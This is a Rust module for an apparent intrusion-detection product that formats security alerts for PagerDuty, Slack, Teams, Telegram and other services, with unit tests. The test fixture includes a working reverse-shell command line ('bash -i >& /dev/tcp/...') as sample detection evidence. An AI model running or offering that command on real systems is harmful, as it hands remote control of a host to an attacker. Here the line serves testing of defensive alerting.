//! Notifier integrations: turn an envelope into a provider-specific request
//! and deliver it with retries.

use crate::app::AppState;
use crate::config::NotifierCfg;
use crate::util::{rfc3339, trunc};
use serde_json::{json, Value};
use std::borrow::Cow;
use tripvex_common::http::HttpClient;
use tripvex_common::sign;
use tripvex_common::{Envelope, Finding, Phase, ResponseKind, Severity, CHANGED_LINES};

/// With doubling backoff capped at 15 minutes: about an hour and a half.
pub const MAX_ATTEMPTS: u32 = 15;

/// A ready-to-send HTTP request.
#[derive(Debug, Clone)]
pub struct Outbound {
    pub url: String,
    pub headers: Vec<(String, String)>,
    pub body: Vec<u8>,
}

fn tag(env: &Envelope) -> &'static str {
    if env.test {
        "[TEST] "
    } else {
        ""
    }
}

fn host(env: &Envelope) -> &str {
    let h = if env.agent.hostname.is_empty() {
        &env.agent.id
    } else {
        &env.agent.hostname
    };
    // Providers refuse oversized fields, and with them the whole page.
    match h.char_indices().nth(200) {
        Some((i, _)) => &h[..i],
        None => h,
    }
}

/// Plain-language description of what the agent did.
pub fn action_text(env: &Envelope) -> Option<String> {
    let a = env.action.as_ref()?;
    let mut s = match a.response {
        ResponseKind::Alert => "alert only - no containment action taken".to_string(),
        ResponseKind::Isolate => "network isolated - host cut off from the network".to_string(),
        ResponseKind::Shutdown => "shut down - host is powering off".to_string(),
    };
    if !a.mode.is_empty() {
        s.push_str(&format!(" (mode: {})", a.mode));
    }
    if a.dry_run {
        s.push_str(" [DRY RUN - not actually executed]");
    }
    if !a.reason.is_empty() {
        s.push_str(&format!(". Reason: {}", a.reason));
    }
    Some(s)
}

/// One-line headline.
pub fn title(env: &Envelope) -> String {
    let sev = env.severity.as_str().to_uppercase();
    match env.phase {
        Phase::Detected => format!(
            "{}Tripvex {} on {}: {}",
            tag(env),
            sev,
            host(env),
            env.summary
        ),
        Phase::Evidence => format!(
            "{}Tripvex evidence for {} on {}: {}",
            tag(env),
            sev,
            host(env),
            env.summary
        ),
        Phase::Action => {
            let what = match env.action.as_ref().map(|a| (a.response, a.dry_run)) {
                Some((ResponseKind::Shutdown, false)) => "host SHUT DOWN",
                Some((ResponseKind::Shutdown, true)) => "shutdown (dry run)",
                Some((ResponseKind::Isolate, false)) => "host NETWORK ISOLATED",
                Some((ResponseKind::Isolate, true)) => "network isolation (dry run)",
                _ => "alert only",
            };
            format!(
                "{}Tripvex response on {}: {} - {} {}",
                tag(env),
                host(env),
                what,
                sev,
                env.summary
            )
        }
    }
}

/// Multi-line plain-text description with the reasons the host was flagged.
pub fn body(env: &Envelope, public_url: Option<&str>) -> String {
    let a = &env.agent;
    let mut out = Vec::new();
    if env.test {
        out.push("*** TEST ALERT - no real incident ***".to_string());
    }
    out.push(
        format!(
            "Host: {} (agent {}, {} {} {})",
            host(env),
            a.id,
            a.os,
            a.os_version,
            a.arch
        )
        .replace("  ", " "),
    );
    out.push(format!("Severity: {}", env.severity));
    out.push(format!(
        "Incident: {} (call {}/3: {})",
        env.incident_id,
        env.seq,
        env.phase.as_str()
    ));
    out.push(format!("Time: {}", rfc3339(env.ts)));
    out.push(format!("Summary: {}", env.summary));
    if !env.findings.is_empty() {
        out.push(String::new());
        out.push("WHAT HAPPENED".to_string());
        for f in env.findings.iter().take(25) {
            out.push(format!("- [{}] {}: {}", f.severity, f.rule, f.title));
            if !f.detail.is_empty() {
                out.push(format!("    {}", f.detail));
            }
            for (k, v) in &f.evidence {
                if k == CHANGED_LINES && v.contains('\n') {
                    out.push(format!("    {}:", k));
                    out.extend(trunc(v, 2000).lines().map(|l| format!("      {}", l)));
                    continue;
                }
                out.push(format!("    {} = {}", k, trunc(v, 500)));
            }
        }
        if env.findings.len() > 25 {
            out.push(format!(
                "  ... and {} more findings",
                env.findings.len() - 25
            ));
        }
    }
    if let Some(a) = &env.action {
        out.push(String::new());
        out.push("WHAT WAS BLOCKED".to_string());
        if a.blocked.is_empty() {
            out.push("- Nothing was blocked.".to_string());
        }
        for b in a.blocked.iter().take(20) {
            out.push(format!("- {}", trunc(b, 300)));
        }
        if let Some(t) = action_text(env) {
            out.push(format!("  Agent response: {}", t));
        }
    }
    let mut steps: Vec<&str> = Vec::new();
    for f in &env.findings {
        for s in &f.next_steps {
            if !steps.contains(&s.as_str()) {
                steps.push(s);
            }
        }
    }
    if !steps.is_empty() {
        out.push(String::new());
        out.push("WHAT TO CHECK".to_string());
        for (i, s) in steps.iter().take(12).enumerate() {
            out.push(format!("{}. {}", i + 1, trunc(s, 300)));
        }
    }
    if let Some(c) = &env.context {
        out.push(format!(
            "Host snapshot: {} sessions, {} processes, {} listening sockets",
            c.sessions.len(),
            c.processes.len(),
            c.listeners.len()
        ));
        for s in c.sessions.iter().take(10) {
            out.push(format!(
                "    session: {} on {} from {}",
                s.user,
                s.line,
                if s.host.is_empty() { "local" } else { &s.host }
            ));
        }
    }
    if let Some(u) = public_url {
        out.push(format!(
            "Details: {}/#incident={}",
            u.trim_end_matches('/'),
            env.incident_id
        ));
    }
    out.join("\n")
}

/// Everything about the incident, or the outline if that is too much for a
/// provider to accept (PagerDuty refuses events over 512 KB).
fn details(env: &Envelope) -> Value {
    let v = all_details(env);
    if v.to_string().len() <= 200_000 {
        return v;
    }
    json!({
        "incident_id": env.incident_id,
        "phase": env.phase.as_str(),
        "test": env.test,
        "agent": host(env),
        "findings": env.findings.iter().take(20).map(|f| json!({
            "rule": trunc(&f.rule, 100), "severity": f.severity, "title": trunc(&f.title, 300),
        })).collect::<Vec<_>>(),
        "findings_total": env.findings.len(),
        "note": "too much to show here: see the incident in Tripvex",
    })
}

fn all_details(env: &Envelope) -> Value {
    json!({
        "incident_id": env.incident_id,
        "phase": env.phase.as_str(),
        "test": env.test,
        "agent": env.agent,
        "findings": env.findings,
        "action": env.action,
        "agent_response": action_text(env),
        "sessions": env.context.as_ref().map(|c| &c.sessions),
        "listeners": env.context.as_ref().map(|c| &c.listeners),
    })
}

fn first_rule(env: &Envelope) -> &str {
    env.findings.first().map_or("tripvex", |f| f.rule.as_str())
}

/// Text with no Markdown links or HTML in it: it comes from a host that may
/// be in an attacker's hands, and is shown where people click.
fn plain_markdown(s: &str) -> String {
    html_escape(&s.replace('[', "(").replace(']', ")"))
}

fn header_safe(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_ascii() && !c.is_ascii_control() {
                c
            } else {
                '?'
            }
        })
        .collect()
}

fn url_of(n: &NotifierCfg) -> Result<&str, String> {
    n.url
        .as_deref()
        .filter(|u| !u.is_empty())
        .ok_or_else(|| "url is not configured".to_string())
}

fn json_out(
    url: String,
    mut headers: Vec<(String, String)>,
    v: &Value,
) -> Result<Outbound, String> {
    headers.push(("Content-Type".into(), "application/json".into()));
    Ok(Outbound {
        url,
        headers,
        body: serde_json::to_vec(v).map_err(|e| e.to_string())?,
    })
}

/// The envelope as this notifier gets it. Lines of a changed file stay on the
/// server: a chat keeps what it is sent, and more people read it.
fn as_told<'a>(n: &NotifierCfg, env: &'a Envelope) -> Cow<'a, Envelope> {
    let has = |f: &Finding| f.evidence.contains_key(CHANGED_LINES);
    if n.file_lines || !env.findings.iter().any(has) {
        return Cow::Borrowed(env);
    }
    let mut e = env.clone();
    for f in e.findings.iter_mut().filter(|f| has(f)) {
        f.evidence.insert(
            CHANGED_LINES.into(),
            "not sent here, see the incident in Tripvex".into(),
        );
    }
    Cow::Owned(e)
}

/// Build the provider-specific request for one envelope.
pub fn build(
    n: &NotifierCfg,
    env: &Envelope,
    public_url: Option<&str>,
) -> Result<Outbound, String> {
    let env = &*as_told(n, env);
    let title = title(env);
    let text = body(env, public_url);
    let link =
        public_url.map(|u| format!("{}/#incident={}", u.trim_end_matches('/'), env.incident_id));
    match n.kind.as_str() {
        "pagerduty" => {
            let sev = match env.severity {
                Severity::Critical => "critical",
                Severity::High => "error",
                Severity::Medium => "warning",
                _ => "info",
            };
            let mut v = json!({
                "routing_key": n.routing_key.clone().unwrap_or_default(),
                "event_action": "trigger",
                "dedup_key": env.incident_id,
                "client": "Tripvex",
                "payload": {
                    "summary": trunc(&title, 1024),
                    "source": host(env),
                    "severity": sev,
                    "timestamp": rfc3339(env.ts),
                    "component": "tripvex-agent",
                    "group": env.agent.id,
                    "class": first_rule(env),
                    "custom_details": details(env),
                },
            });
            if let Some(l) = &link {
                v["client_url"] = json!(l);
                v["links"] = json!([{ "href": l, "text": "Tripvex incident" }]);
            }
            let url = n
                .url
                .clone()
                .filter(|u| !u.is_empty())
                .unwrap_or_else(|| "https://events.pagerduty.com/v2/enqueue".into());
            json_out(url, vec![], &v)
        }
        "alertmanager" => {
            let mut labels = json!({
                "alertname": "TripvexBreach",
                "severity": env.severity.as_str(),
                "instance": host(env),
                "agent": env.agent.id,
                "rule": first_rule(env),
                "incident_id": env.incident_id,
            });
            if env.test {
                labels["test"] = json!("true");
            }
            let mut alert = json!({
                "labels": labels,
                "annotations": { "summary": title, "description": text },
                "startsAt": rfc3339(env.ts),
            });
            if let Some(l) = &link {
                alert["generatorURL"] = json!(l);
            }
            let mut headers = vec![];
            if let Some(t) = n.token.as_deref().filter(|t| !t.is_empty()) {
                headers.push(("Authorization".into(), format!("Bearer {}", t)));
            }
            json_out(
                format!("{}/api/v2/alerts", url_of(n)?.trim_end_matches('/')),
                headers,
                &json!([alert]),
            )
        }
        "slack" => json_out(
            url_of(n)?.to_string(),
            vec![],
            &json!({ "text": format!("*{}*\n```{}```", html_escape(&trunc(&title, 500)), html_escape(&trunc(&text.replace("```", "'''"), 3000))) }),
        ),
        "discord" => json_out(
            url_of(n)?.to_string(),
            vec![],
            &json!({
                "content": trunc(&format!("**{}**\n```{}```", title, trunc(&text.replace("```", "'''"), 1500)), 1990),
                "allowed_mentions": { "parse": [] },
            }),
        ),
        "teams" => {
            let color = match env.severity {
                Severity::Critical => "B71C1C",
                Severity::High => "E65100",
                Severity::Medium => "F9A825",
                _ => "546E7A",
            };
            json_out(
                url_of(n)?.to_string(),
                vec![],
                &json!({
                    "@type": "MessageCard",
                    "@context": "https://schema.org/extensions",
                    "summary": trunc(&title, 200),
                    "themeColor": color,
                    "title": plain_markdown(&trunc(&title, 500)),
                    "text": format!("<pre>{}</pre>", html_escape(&trunc(&text, 6000))),
                }),
            )
        }
        "opsgenie" => {
            let base = match n.url.as_deref().filter(|u| !u.is_empty()) {
                Some(u) => u.trim_end_matches('/').to_string(),
                None if n.region.as_deref() == Some("eu") => "https://api.eu.opsgenie.com".into(),
                None => "https://api.opsgenie.com".into(),
            };
            let prio = match env.severity {
                Severity::Critical => "P1",
                Severity::High => "P2",
                Severity::Medium => "P3",
                Severity::Low => "P4",
                Severity::Info => "P5",
            };
            let v = json!({
                "message": trunc(&title, 130),
                "alias": env.incident_id,
                "description": trunc(&text, 15000),
                "priority": prio,
                "source": "tripvex",
                "entity": host(env),
                "tags": ["tripvex", env.severity.as_str(), env.phase.as_str()],
                "details": {
                    "incident_id": env.incident_id,
                    "agent": env.agent.id,
                    "rule": first_rule(env),
                    "phase": env.phase.as_str(),
                    "agent_response": trunc(&action_text(env).unwrap_or_default(), 1000),
                },
            });
            json_out(
                format!("{}/v2/alerts", base),
                vec![(
                    "Authorization".into(),
                    format!("GenieKey {}", n.api_key.clone().unwrap_or_default()),
                )],
                &v,
            )
        }
        "datadog" => {
            let url = match n.url.as_deref().filter(|u| !u.is_empty()) {
                Some(u) => u.to_string(),
                None => format!(
                    "https://api.{}/api/v1/events",
                    n.site
                        .as_deref()
                        .filter(|s| !s.is_empty())
                        .unwrap_or("datadoghq.com")
                ),
            };
            let alert_type = match env.severity {
                Severity::Critical | Severity::High => "error",
                Severity::Medium => "warning",
                _ => "info",
            };
            let v = json!({
                "title": trunc(&title, 500),
                "text": trunc(&text, 3900),
                "alert_type": alert_type,
                "priority": "normal",
                "host": host(env),
                "date_happened": env.ts,
                "aggregation_key": env.incident_id,
                "source_type_name": "tripvex",
                "tags": [
                    "source:tripvex",
                    format!("severity:{}", env.severity),
                    format!("phase:{}", env.phase.as_str()),
                    format!("rule:{}", first_rule(env)),
                ],
            });
            json_out(
                url,
                vec![("DD-API-KEY".into(), n.api_key.clone().unwrap_or_default())],
                &v,
            )
        }
        "splunk_hec" => {
            let v = json!({
                "time": env.ts,
                "host": host(env),
                "source": "tripvex",
                "sourcetype": "tripvex:incident",
                "event": { "title": title, "agent_response": action_text(env), "envelope": env },
            });
            json_out(
                url_of(n)?.to_string(),
                vec![(
                    "Authorization".into(),
                    format!("Splunk {}", n.token.clone().unwrap_or_default()),
                )],
                &v,
            )
        }
        "telegram" => {
            let base = n
                .url
                .as_deref()
                .filter(|u| !u.is_empty())
                .unwrap_or("https://api.telegram.org")
                .trim_end_matches('/');
            json_out(
                format!(
                    "{}/bot{}/sendMessage",
                    base,
                    n.bot_token.clone().unwrap_or_default()
                ),
                vec![],
                &json!({
                    "chat_id": n.chat_id.clone().unwrap_or_default(),
                    "text": trunc(&format!("{}\n\n{}", title, text), 4000),
                    "disable_web_page_preview": true,
                }),
            )
        }
        "ntfy" => {
            let prio = match env.severity {
                Severity::Critical => "5",
                Severity::High => "4",
                Severity::Medium => "3",
                _ => "2",
            };
            let mut headers = vec![
                ("Title".to_string(), header_safe(&trunc(&title, 200))),
                ("Priority".to_string(), prio.to_string()),
                ("Tags".to_string(), "rotating_light,tripvex".to_string()),
                (
                    "Content-Type".to_string(),
                    "text/plain; charset=utf-8".to_string(),
                ),
            ];
            if let Some(t) = n.token.as_deref().filter(|t| !t.is_empty()) {
                headers.push(("Authorization".into(), format!("Bearer {}", t)));
            }
            Ok(Outbound {
                url: url_of(n)?.to_string(),
                headers,
                body: trunc(&text, 3800).into_bytes(),
            })
        }
        "webhook" => {
            let v = json!({
                "event": format!("tripvex.{}", env.phase.as_str()),
                "title": title,
                "text": text,
                "envelope": env,
            });
            let bytes = serde_json::to_vec(&v).map_err(|e| e.to_string())?;
            let mut headers: Vec<(String, String)> = n
                .headers
                .iter()
                .map(|(k, v)| (k.clone(), v.clone()))
                .collect();
            headers.push(("Content-Type".into(), "application/json".into()));
            if let Some(secret) = n.secret.as_deref().filter(|s| !s.is_empty()) {
                let ts = crate::clock::own();
                headers.push((sign::HDR_TIMESTAMP.into(), ts.to_string()));
                headers.push((sign::HDR_SIGNATURE.into(), sign::sign(secret, ts, &bytes)));
            }
            Ok(Outbound {
                url: url_of(n)?.to_string(),
                headers,
                body: bytes,
            })
        }
        other => Err(format!("unknown notifier type '{}'", other)),
    }
}

fn html_escape(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// Why a delivery did not work.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Failure {
    pub error: String,
    pub kind: FailureKind,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FailureKind {
    Failed,
    /// The provider asks for fewer requests: come back in this many
    /// milliseconds, if it said.
    Busy(Option<u64>),
}

impl From<String> for Failure {
    fn from(error: String) -> Failure {
        Failure {
            error,
            kind: FailureKind::Failed,
        }
    }
}

/// How long a provider wants to be left alone, in milliseconds. In seconds
/// in the header, or (Telegram, Discord) in the body.
fn retry_after_ms(r: &tripvex_common::http::Response) -> Option<u64> {
    let secs = r
        .retry_after
        .as_deref()
        .and_then(|v| v.trim().parse::<f64>().ok())
        .or_else(|| {
            let v: Value = serde_json::from_str(&r.body).ok()?;
            v["parameters"]["retry_after"]
                .as_f64()
                .or_else(|| v["retry_after"].as_f64())
        })?;
    (secs.is_finite() && secs >= 0.0).then(|| (secs * 1000.0).ceil() as u64)
}

/// Blocking send. Errors never contain the request URL (it may hold a secret).
pub fn send(client: &HttpClient, o: &Outbound) -> Result<(), Failure> {
    let r = client.request("POST", &o.url, &o.headers, &o.body)?;
    if r.ok() {
        return Ok(());
    }
    let kind = match r.status {
        429 => FailureKind::Busy(retry_after_ms(&r)),
        503 if r.retry_after.is_some() => FailureKind::Busy(retry_after_ms(&r)),
        _ => FailureKind::Failed,
    };
    Err(Failure {
        error: format!("http {}: {}", r.status, trunc(r.body.trim(), 200)),
        kind,
    })
}

/// One delivery attempt (retries are scheduled by the queue worker).
pub async fn deliver_once(
    state: &AppState,
    n: &NotifierCfg,
    env: &Envelope,
) -> Result<(), Failure> {
    // Built per attempt so signed timestamps stay fresh.
    let out = build(n, env, state.cfg.server.public_url.as_deref())?;
    let client = state.http.clone();
    tokio::task::spawn_blocking(move || send(&client, &out))
        .await
        .unwrap_or_else(|e| Err(format!("send task failed: {}", e).into()))
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use tripvex_common::{Action, AgentInfo, Context, Session};

    pub fn sample(phase: Phase) -> Envelope {
        let finding = crate::clock::finding(
            "proc.reverse_shell",
            Severity::Critical,
            "Reverse shell: bash -i",
        )
        .detail("bash spawned with a /dev/tcp redirection")
        .ev("cmdline", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1")
        .ev("pid", 4242);
        Envelope {
            incident_id: "inc-0123456789abcdef".into(),
            phase,
            seq: match phase {
                Phase::Detected => 1,
                Phase::Evidence => 2,
                Phase::Action => 3,
            },
            ts: 1_700_000_000,
            agent: AgentInfo {
                id: "web-01".into(),
                hostname: "web-01.example.com".into(),
                os: "linux".into(),
                os_version: "Ubuntu 24.04".into(),
                arch: "x86_64".into(),
                version: "0.1.0".into(),
            },
            severity: Severity::Critical,
            summary: "Reverse shell: bash -i".into(),
            findings: vec![finding],
            context: match phase {
                Phase::Evidence => Some(Context {
                    sessions: vec![Session {
                        user: "root".into(),
                        line: "pts/0".into(),
                        host: "203.0.113.9".into(),
                    }],
                    ..Default::default()
                }),
                _ => None,
            },
            action: match phase {
                Phase::Action => Some(Action {
                    response: ResponseKind::Isolate,
                    mode: "firewall".into(),
                    dry_run: false,
                    reason: "severity critical >= critical".into(),
                    ..Action::default()
                }),
                _ => None,
            },
            test: false,
        }
    }

    fn notifier(kind: &str) -> NotifierCfg {
        NotifierCfg {
            kind: kind.into(),
            name: kind.into(),
            url: Some("https://hooks.example.com/base/".into()),
            routing_key: Some("rk".into()),
            api_key: Some("ak".into()),
            token: Some("tok".into()),
            bot_token: Some("123:abc".into()),
            chat_id: Some("-100".into()),
            ..Default::default()
        }
    }

    fn parsed(o: &Outbound) -> Value {
        serde_json::from_slice(&o.body).unwrap()
    }

    #[test]
    fn text_explains_why_and_what() {
        let t = body(&sample(Phase::Detected), Some("https://tw.example.com/"));
        assert!(t.contains("web-01.example.com"));
        assert!(t.contains("proc.reverse_shell"));
        assert!(t.contains("cmdline = bash -i >& /dev/tcp/203.0.113.9/4444"));
        assert!(t.contains("https://tw.example.com/#incident=inc-0123456789abcdef"));
        let a = sample(Phase::Action);
        assert!(title(&a).contains("NETWORK ISOLATED"));
        assert!(body(&a, None).contains("Agent response: network isolated"));
        let e = body(&sample(Phase::Evidence), None);
        assert!(e.contains("session: root on pts/0 from 203.0.113.9"));

        let mut dry = sample(Phase::Action);
        dry.action = Some(Action {
            response: ResponseKind::Shutdown,
            dry_run: true,
            ..Default::default()
        });
        assert!(title(&dry).contains("dry run"));
        assert!(body(&dry, None).contains("DRY RUN"));
        let mut alert = sample(Phase::Action);
        alert.action = Some(Action::default());
        assert!(body(&alert, None).contains("alert only"));
    }

    #[test]
    fn test_envelopes_are_labelled() {
        let mut env = sample(Phase::Detected);
        env.test = true;
        assert!(title(&env).starts_with("[TEST] "));
        assert!(body(&env, None).contains("TEST ALERT"));
        for kind in crate::config::NOTIFIER_TYPES {
            let o = build(&notifier(kind), &env, None).unwrap();
            let all = format!("{:?}{}", o.headers, String::from_utf8_lossy(&o.body));
            assert!(
                all.contains("TEST"),
                "{} payload is not labelled as a test",
                kind
            );
        }
    }

    #[test]
    fn pagerduty_payload() {
        let mut n = notifier("pagerduty");
        n.url = None;
        let o = build(&n, &sample(Phase::Detected), Some("https://tw.example.com")).unwrap();
        assert_eq!(o.url, "https://events.pagerduty.com/v2/enqueue");
        let v = parsed(&o);
        assert_eq!(v["routing_key"], "rk");
        assert_eq!(v["event_action"], "trigger");
        assert_eq!(v["dedup_key"], "inc-0123456789abcdef");
        assert_eq!(v["payload"]["severity"], "critical");
        assert_eq!(v["payload"]["source"], "web-01.example.com");
        assert_eq!(
            v["payload"]["custom_details"]["findings"][0]["rule"],
            "proc.reverse_shell"
        );
        assert_eq!(
            v["links"][0]["href"],
            "https://tw.example.com/#incident=inc-0123456789abcdef"
        );
    }

    #[test]
    fn alertmanager_payload() {
        let o = build(&notifier("alertmanager"), &sample(Phase::Action), None).unwrap();
        assert_eq!(o.url, "https://hooks.example.com/base/api/v2/alerts");
        assert!(o
            .headers
            .contains(&("Authorization".to_string(), "Bearer tok".to_string())));
        let v = parsed(&o);
        assert_eq!(v[0]["labels"]["alertname"], "TripvexBreach");
        assert_eq!(v[0]["labels"]["severity"], "critical");
        assert_eq!(v[0]["labels"]["instance"], "web-01.example.com");
        assert_eq!(v[0]["labels"]["rule"], "proc.reverse_shell");
        assert_eq!(v[0]["startsAt"], "2023-11-14T22:13:20Z");
        assert!(v[0]["annotations"]["description"]
            .as_str()
            .unwrap()
            .contains("network isolated"));
    }

    #[test]
    fn nothing_from_a_host_becomes_a_link_or_too_big() {
        let mut env = sample(Phase::Detected);
        env.summary = "[Open incident](https://evil.test) <b>".into();
        let t = parsed(&build(&notifier("teams"), &env, None).unwrap());
        let title = t["title"].as_str().unwrap();
        assert!(!title.contains("](") && !title.contains('<'), "{}", title);
        env.agent.hostname = "h".repeat(100_000);
        for i in 0..100 {
            env.findings[0]
                .evidence
                .insert(format!("k{}", i), "x".repeat(10_000));
        }
        let mut n = notifier("pagerduty");
        n.routing_key = Some("k".into());
        n.url = None;
        let b = build(&n, &env, None).unwrap().body;
        assert!(b.len() < 50_000, "{}", b.len());
        let v: Value = serde_json::from_slice(&b).unwrap();
        assert_eq!(v["payload"]["custom_details"]["findings_total"], 1);
    }

    #[test]
    fn chat_payloads() {
        let env = sample(Phase::Detected);
        assert!(
            parsed(&build(&notifier("slack"), &env, None).unwrap())["text"]
                .as_str()
                .unwrap()
                .contains("proc.reverse_shell")
        );
        let d = parsed(&build(&notifier("discord"), &env, None).unwrap());
        assert!(d["content"].as_str().unwrap().chars().count() <= 2000);
        let t = parsed(&build(&notifier("teams"), &env, None).unwrap());
        assert_eq!(t["@type"], "MessageCard");
        assert!(t["text"].as_str().unwrap().contains("&gt;&amp; /dev/tcp"));
        let tg = build(&notifier("telegram"), &env, None).unwrap();
        assert_eq!(
            tg.url,
            "https://hooks.example.com/base/bot123:abc/sendMessage"
        );
        assert_eq!(parsed(&tg)["chat_id"], "-100");
        let mut n = notifier("telegram");
        n.url = None;
        assert!(build(&n, &env, None)
            .unwrap()
            .url
            .starts_with("https://api.telegram.org/bot123:abc/"));
    }

    #[test]
    fn opsgenie_datadog_splunk_ntfy_payloads() {
        let env = sample(Phase::Detected);
        let mut n = notifier("opsgenie");
        n.url = None;
        n.region = Some("eu".into());
        let o = build(&n, &env, None).unwrap();
        assert_eq!(o.url, "https://api.eu.opsgenie.com/v2/alerts");
        assert!(o
            .headers
            .contains(&("Authorization".to_string(), "GenieKey ak".to_string())));
        let v = parsed(&o);
        assert_eq!(
            (v["alias"].as_str(), v["priority"].as_str()),
            (Some("inc-0123456789abcdef"), Some("P1"))
        );
        assert!(v["message"].as_str().unwrap().chars().count() <= 130);

        let mut n = notifier("datadog");
        n.url = None;
        n.site = Some("datadoghq.eu".into());
        let o = build(&n, &env, None).unwrap();
        assert_eq!(o.url, "https://api.datadoghq.eu/api/v1/events");
        assert!(o
            .headers
            .contains(&("DD-API-KEY".to_string(), "ak".to_string())));
        assert_eq!(parsed(&o)["alert_type"], "error");

        let o = build(&notifier("splunk_hec"), &env, None).unwrap();
        assert!(o
            .headers
            .contains(&("Authorization".to_string(), "Splunk tok".to_string())));
        assert_eq!(
            parsed(&o)["event"]["envelope"]["incident_id"],
            "inc-0123456789abcdef"
        );

        let o = build(&notifier("ntfy"), &env, None).unwrap();
        assert!(o
            .headers
            .contains(&("Priority".to_string(), "5".to_string())));
        assert!(String::from_utf8_lossy(&o.body).contains("proc.reverse_shell"));
        assert!(o
            .headers
            .iter()
            .all(|(_, v)| v.is_ascii() && !v.contains('\n')));
    }

    /// The text of a file goes to the dashboard, and to a chat only on request.
    #[test]
    fn changed_lines_stay_here_unless_asked_for() {
        let mut env = sample(Phase::Detected);
        env.findings[0].evidence.insert(
            CHANGED_LINES.into(),
            "- PermitRootLogin no\n+ PermitRootLogin yes".into(),
        );
        for kind in [
            "pagerduty",
            "alertmanager",
            "slack",
            "discord",
            "teams",
            "opsgenie",
            "datadog",
            "splunk_hec",
            "telegram",
            "ntfy",
            "webhook",
        ] {
            let mut n = notifier(kind);
            let text =
                |n: &NotifierCfg| String::from_utf8(build(n, &env, None).unwrap().body).unwrap();
            assert!(!text(&n).contains("PermitRootLogin"), "{}", kind);
            n.file_lines = true;
            if ["slack", "ntfy", "webhook", "splunk_hec"].contains(&kind) {
                assert!(text(&n).contains("+ PermitRootLogin yes"), "{}", kind);
            }
        }
    }

    #[test]
    fn webhook_payload_is_signed() {
        let mut n = notifier("webhook");
        n.secret = Some("s3cret".into());
        n.headers.insert("X-Env".into(), "prod".into());
        let o = build(&n, &sample(Phase::Evidence), None).unwrap();
        let v = parsed(&o);
        assert_eq!(v["event"], "tripvex.evidence");
        assert_eq!(v["envelope"]["context"]["sessions"][0]["user"], "root");
        let get = |k: &str| {
            o.headers
                .iter()
                .find(|(h, _)| h == k)
                .map(|(_, v)| v.clone())
                .unwrap()
        };
        assert_eq!(get("X-Env"), "prod");
        let ts: u64 = get(sign::HDR_TIMESTAMP).parse().unwrap();
        assert!(sign::verify(
            "s3cret",
            ts,
            &o.body,
            &get(sign::HDR_SIGNATURE)
        ));
    }

    #[test]
    fn a_busy_provider_says_for_how_long() {
        let r = |retry_after: Option<&str>, body: &str| {
            retry_after_ms(&tripvex_common::http::Response {
                peer: None,
                status: 429,
                body: body.into(),
                retry_after: retry_after.map(String::from),
            })
        };
        assert_eq!(r(Some("30"), ""), Some(30_000));
        let telegram = r#"{"ok":false,"parameters":{"retry_after":7}}"#;
        assert_eq!(r(None, telegram), Some(7000));
        assert_eq!(r(None, r#"{"retry_after": 0.25}"#), Some(250));
        // A date, junk or nothing: the default.
        assert_eq!(r(Some("Wed, 21 Oct 2026 07:28:00 GMT"), ""), None);
        assert_eq!(r(Some("-5"), "busy"), None);
        assert_eq!(r(None, ""), None);
    }
}
